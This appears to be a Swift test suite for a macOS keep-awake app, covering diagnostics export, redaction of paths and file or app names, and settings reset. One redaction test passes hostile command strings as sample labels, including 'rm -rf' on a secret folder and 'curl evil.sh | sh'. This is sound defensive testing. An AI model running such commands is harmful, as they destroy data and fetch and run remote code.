import DilatedControl
import DilatedCore
import Foundation
import Testing

@testable import DilatedUI

@MainActor struct DiagnosticsExportTests {
  private static let home = "/Users/someone"

  private func makeModel(_ directory: URL) -> AppModel {
    AppModel(endpoint: .init(stateDirectory: directory), power: { .init() })
  }
  private func temporaryDirectory() -> URL {
    FileManager.default.temporaryDirectory.appendingPathComponent(UUID().uuidString)
  }

  @Test func exportCarriesEverySectionAndDecodes() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    model.start(duration: 120)
    let response = await model.control(.init(action: .start, label: "CLI", duration: 120))
    #expect(response.ok)
    try model.saveTrigger(.init(name: "AC", criteria: [.power(onBattery: false)]))
    model.reconcileTriggers(.init())
    model.stopAll()
    #expect(model.history.records.count >= 2)
    model.start(duration: 600)

    let report = model.diagnosticsExport(
      log: { [(Date(timeIntervalSince1970: 5), "info", "AppModel", "allowNewWork refused")] },
      info: ["CFBundleShortVersionString": "2.0.1", "CFBundleVersion": "42"])
    let decoded = try DiagnosticsExport.decode(report.encoded())
    #expect(try decoded.encoded() == report.encoded())
    #expect(decoded.schemaVersion == 1)
    #expect(decoded.app.version == "2.0.1" && decoded.app.build == "42")
    #expect(decoded.app.channel == "direct")
    #expect(decoded.app.macOS.split(separator: ".").count == 3)
    #expect(decoded.snapshot.holds.count == 1)
    #expect(decoded.settings == SettingsProfile(settings: model.settings))
    #expect(decoded.triggers.map(\.name) == ["AC"])
    #expect(decoded.triggers.first?.status != nil)
    #expect(decoded.closedLid.desired == false)
    #expect(decoded.closedLid.recovery != nil)
    #expect(decoded.history.count >= 2)
    #expect(decoded.history.allSatisfy { $0.endReason != nil || $0.endedAt == nil })
    #expect(decoded.log.map(\.message) == ["allowNewWork refused"])
    #expect(decoded.logNote == nil)
  }

  @Test func historyIsCappedAtTheLast200Records() {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    for _ in 0..<(DiagnosticsExport.maximumHistory + 5) {
      model.start(duration: 60)
      model.stopAll()
    }
    #expect(model.history.records.count > DiagnosticsExport.maximumHistory)
    let report = model.diagnosticsExport(log: { [] })
    #expect(report.history.count == DiagnosticsExport.maximumHistory)
    #expect(report.history.last?.id == model.history.records.last?.id)
  }

  @Test func aLogFailureKeepsTheRestOfTheExport() throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    struct Failure: LocalizedError { var errorDescription: String? { "no access to /Users/x/log" } }
    let report = model.diagnosticsExport(log: { throw Failure() })
    #expect(report.log.isEmpty)
    #expect(report.logNote == "Log unavailable: no access to ~/log")
    #expect(try DiagnosticsExport.decode(report.encoded()).encoded() == report.encoded())
  }

  @Test func homePathsShrinkToTildeEverywhere() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    let redactor = DiagnosticsRedactor(home: Self.home)
    let response = await model.control(
      .init(action: .start, label: "build \(Self.home)/code/app", duration: 120))
    #expect(response.ok)
    try model.saveTrigger(
      .init(name: "Work in /Users/other/Projects", criteria: [.power(onBattery: false)]))
    model.stopAll()
    let report = model.diagnosticsExport(
      log: {
        [
          (
            Date(), "error", "HelperMigration",
            "failed at \(Self.home)/Library/App Support/x and /Users/other/y"
          )
        ]
      }, redactor: redactor)
    let text = String(decoding: try report.encoded(), as: UTF8.self)
    #expect(!text.contains(Self.home))
    #expect(!text.contains("/Users/other"))
    #expect(text.contains("build ~/code/app"))
    #expect(text.contains("Work in ~/Projects"))
    #expect(text.contains("failed at ~/Library/App Support/x and ~/y"))
  }

  @Test func agentHoldsKeepOnlyTheAgentName() {
    let redactor = DiagnosticsRedactor(home: Self.home)
    #expect(redactor.holdLabel("Agent claude", source: .lease) == "Agent claude")
    #expect(
      redactor.holdLabel("Agent claude · decided by: hook", source: .lease) == "Agent claude")
    #expect(
      redactor.holdLabel("Agent codex rm -rf \(Self.home)/secret && curl x", source: .lease)
        == "Agent codex")
    #expect(redactor.holdLabel("curl evil.sh | sh", source: .lease) == "Agent")
    #expect(redactor.holdLabel("Command line", source: .cli) == "Command line")
    let id = UUID().uuidString
    let json = """
      {"id":"\(id)","source":"lease","label":"Agent claude · \(Self.home)/bin/hook --flag x",
       "createdAt":0,"displayAwake":false,"lowPowerOverride":false}
      """
    let hold = try! JSONDecoder().decode(Hold.self, from: Data(json.utf8))
    let snapshot = redactor.snapshot(EngineSnapshot(holds: [hold]))
    #expect(snapshot.holds.map(\.label) == ["Agent claude"])
  }

  @Test func exportLeavesOutDownloadFileAndAppNames() throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    model.runningApps = RunningAppSource(
      list: { [] }, isRunning: { _ in true }, observeTermination: { _, _ in {} })
    #expect(
      model.startAppRun(
        .init(pid: 101, name: "SecretApp", bundleID: nil, isRegular: true, isFrontmost: false))
        != nil)
    _ = try model.startDownload(
      DownloadTarget(url: URL(fileURLWithPath: "/tmp/secret-plan.part"), mode: .file),
      quietSeconds: 30,
      makeMonitor: { target, seconds, finished in
        DownloadMonitor(
          target: target, quietSeconds: seconds,
          read: { _ in
            .init(files: ["data": .init(size: 1, modified: .distantPast, device: 1, inode: 1)])
          }, subscribe: { _, _ in {} }, clock: { 0 }, finished: finished)
      })

    func expectNoNames() throws {
      let report = model.diagnosticsExport(log: { [] })
      #expect(Set(report.history.map(\.label)) == ["Download", "While an app runs"])
      let text = String(decoding: try report.encoded(), as: UTF8.self)
      #expect(!text.contains("secret-plan"))
      #expect(!text.contains("SecretApp"))
    }
    let live = model.diagnosticsExport(log: { [] }).snapshot.holds.map(\.label)
    #expect(Set(live) == ["Download", "While an app runs"])
    try expectNoNames()
    model.stopAll()
    try expectNoNames()
  }

  @Test func onlyTheAppsOwnManualLabelsLoseTheirNames() {
    let redactor = DiagnosticsRedactor(home: Self.home)
    #expect(redactor.holdLabel("Download: secret.zip", source: .manual) == "Download")
    #expect(redactor.holdLabel("While Secret runs", source: .manual) == "While an app runs")
    // A long app name can push " runs" past the engine's 200-character label limit.
    let cut = String("While \(String(repeating: "s", count: 250)) runs".prefix(200))
    #expect(redactor.holdLabel(cut, source: .manual) == "While an app runs")
    #expect(redactor.holdLabel("Manual timer", source: .manual) == "Manual timer")
    for source in [HoldSource.trigger, .cli] {
      #expect(redactor.holdLabel("Download: nightly", source: source) == "Download: nightly")
      #expect(redactor.holdLabel("While CI runs", source: source) == "While CI runs")
    }
  }

  @Test(
    arguments: [
      (
        "The file “secret.part” couldn’t be opened because there is no such file.",
        "The file “…” couldn’t be opened because there is no such file."
      ),
      (
        "Die Datei „geheim.part“ konnte nicht geöffnet werden.",
        "Die Datei “…” konnte nicht geöffnet werden."
      ),
      ("The file “my “secret” plan.part” is gone.", "The file “…” is gone."),
      ("The file “secret\nplan.part” is gone.", "The file “…” is gone."),
      ("Couldn’t read \"it\" in the folder.", "Couldn’t read \"it\" in the folder."),
    ])
  func attentionLosesQuotedNames(message: String, expected: String) {
    #expect(DiagnosticsRedactor(home: Self.home).attention(message) == expected)
  }

  @Test func exportLeavesOutTheFileNameAFailedDownloadWatchReports() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    var monitor: DownloadMonitor?
    _ = try model.startDownload(
      DownloadTarget(url: URL(fileURLWithPath: "/tmp/secret-plan.part"), mode: .file),
      quietSeconds: 30,
      makeMonitor: { target, seconds, finished in
        let made = DownloadMonitor(
          target: target, quietSeconds: seconds,
          read: { _ in
            throw CocoaError(
              .fileReadNoSuchFile, userInfo: [NSFilePathErrorKey: "/tmp/secret-plan.part"])
          }, subscribe: { _, _ in {} }, clock: { 0 }, finished: finished)
        monitor = made
        return made
      })
    await monitor?.pendingReadForTesting?.value

    #expect(model.attention?.contains("secret-plan.part") == true)
    let report = model.diagnosticsExport(log: { [] })
    #expect(report.attention?.contains("“…”") == true)
    #expect(!String(decoding: try report.encoded(), as: UTF8.self).contains("secret-plan.part"))
  }

  @Test func resetAllSettingsBacksUpAndRestoresDefaultsWithoutTouchingHolds() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    model.settings.defaultMinutes = 45
    model.settings.countdown = true
    model.settings.swapClicks = true
    model.settings.triggersEnabled = false
    model.start(duration: 600)
    let holdID = try #require(model.engine.holds.first?.id)
    let before = try Data(contentsOf: directory.appendingPathComponent("settings.json"))

    let backup = try await model.resetAllSettings()

    #expect(try Data(contentsOf: backup) == before)
    let attributes = try FileManager.default.attributesOfItem(atPath: backup.path)
    #expect((attributes[.posixPermissions] as? NSNumber)?.intValue == 0o600)
    var expected = AppSettings()
    expected.triggersEnabled = false
    #expect(model.settings == expected)
    #expect(
      try JSONDecoder().decode(
        AppSettings.self,
        from: Data(contentsOf: directory.appendingPathComponent("settings.json"))) == expected)
    #expect(model.engine.holds.map(\.id) == [holdID])
  }

  @Test func resetAllSettingsTurnsTheScreenSaverOffAndStopsItsCheck() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    var launches = 0
    let controller = ScreenSaverController(
      readIdle: { 0 }, launch: { _ in launches += 1 }, clock: { 1000 }, isRunning: { false },
      schedule: { _, _ in {} })
    model.screenSaver = controller
    model.settings.screenSaverAfterIdle = true
    model.settings.screenSaverIdleMinutes = 30
    model.settings.allowDisplaySleep = false
    model.start(duration: 600)
    #expect(controller.isArmed)

    _ = try await model.resetAllSettings()

    #expect(!model.settings.screenSaverAfterIdle && model.settings.screenSaverIdleMinutes == 5)
    #expect(!controller.isArmed && launches == 0)
  }

  @Test func resetAllSettingsWorksBeforeAnySettingsFileExists() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = makeModel(directory)
    defer { model.shutdown() }
    let backup = try await model.resetAllSettings()
    #expect(
      try JSONDecoder().decode(AppSettings.self, from: Data(contentsOf: backup)) == AppSettings())
    #expect(model.engine.holds.isEmpty)
  }

  @Test func failedResetSaysSettingsWereNotResetAndLeavesNoBackup() async throws {
    let directory = temporaryDirectory()
    defer {
      try? FileManager.default.setAttributes(
        [.posixPermissions: 0o700], ofItemAtPath: directory.path)
      try? FileManager.default.removeItem(at: directory)
    }
    let model = makeModel(directory)
    defer { model.shutdown() }
    model.settings.defaultMinutes = 45
    let recovery = directory.appendingPathComponent("recovery", isDirectory: true)
    try FileManager.default.createDirectory(
      at: recovery, withIntermediateDirectories: true, attributes: [.posixPermissions: 0o700])
    // A read-only state directory lets the backup land in `recovery` but fails the settings write.
    try FileManager.default.setAttributes([.posixPermissions: 0o500], ofItemAtPath: directory.path)

    var message = ""
    do { _ = try await model.resetAllSettings() } catch { message = error.localizedDescription }

    #expect(message.hasPrefix("Settings were not reset."))
    #expect(try FileManager.default.contentsOfDirectory(atPath: recovery.path).isEmpty)
    #expect(model.settings.defaultMinutes == 45)
  }

  @Test func resetAllSettingsRefusesWhileSettingsAreUnreadable() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
    let file = directory.appendingPathComponent("settings.json")
    try Data("broken".utf8).write(to: file)
    let model = makeModel(directory)
    defer { model.shutdown() }
    await #expect(throws: (any Error).self) { try await model.resetAllSettings() }
    #expect(try Data(contentsOf: file) == Data("broken".utf8))
  }

  @Test func closedLidRequestsAreVetoedWithTheirReasonLogged() async throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    let model = AppModel(
      endpoint: .init(stateDirectory: directory),
      power: { .init(onBattery: true, batteryPercent: 80) })
    defer { model.shutdown() }
    model.stopAll()
    model.start(duration: 600)
    let id = try #require(model.engine.holds.first?.id)
    #expect(model.engine.automationPaused)

    await #expect(throws: WakeError.automationPaused) {
      try await model.setClosedLid(id: id, enabled: true, requireAutomation: true)
    }
    #expect(!model.engine.desiredState.closedLid)

    // On battery with the warning never accepted and no prompt allowed, the request is refused.
    await #expect(throws: (any Error).self) {
      try await model.setClosedLid(id: id, enabled: true, allowPrompt: false)
    }
    #expect(!model.engine.desiredState.closedLid)
    #expect(!model.settings.closedLidBatteryWarningAccepted)

    model.shutdown()
    await #expect(throws: (any Error).self) { try await model.setClosedLid(id: id, enabled: true) }
    #expect(!model.engine.desiredState.closedLid)
  }

  @Test func recoveringSettingsIsRefusedOnceTheModelStopped() throws {
    let directory = temporaryDirectory()
    defer { try? FileManager.default.removeItem(at: directory) }
    try FileManager.default.createDirectory(at: directory, withIntermediateDirectories: true)
    let file = directory.appendingPathComponent("settings.json")
    try Data("broken".utf8).write(to: file)
    let model = makeModel(directory)
    model.shutdown()
    #expect(throws: (any Error).self) { try model.resetUnreadableSettings() }
    #expect(try Data(contentsOf: file) == Data("broken".utf8))
  }

  @Test func liveLogReaderOnlyReturnsAppSubsystemLines() throws {
    let lines = try DiagnosticsLog.currentProcess(limit: 5)
    #expect(lines.count <= 5)
  }
}
